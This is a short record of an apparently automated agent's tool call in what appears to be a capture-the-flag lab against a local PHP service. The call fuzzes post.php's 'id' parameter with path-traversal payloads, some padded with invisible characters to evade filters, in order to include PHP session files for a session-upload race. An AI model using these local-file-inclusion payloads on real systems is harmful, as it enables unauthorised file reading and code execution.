# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":10,"regexp-match":"FLAG\\{|system|upload_progress|Post not found|\\w{8,}","url":"http://127.0.0.1:32875/post.php?id={{params(path)}}","variables":{"path":["../../../..​/var/lib/php/sessions/sess_pwnx91","../../../..​/tmp/sess_pwnx91","../..​/var/lib/php/sessions/sess_pwnx91","../../var/lib/php/sessions/sess_pwnx91","../../tmp/sess_pwnx91","../../../../tmp/sess_pwnx91"]}},"identifier":"sess_file_race_include"}
```

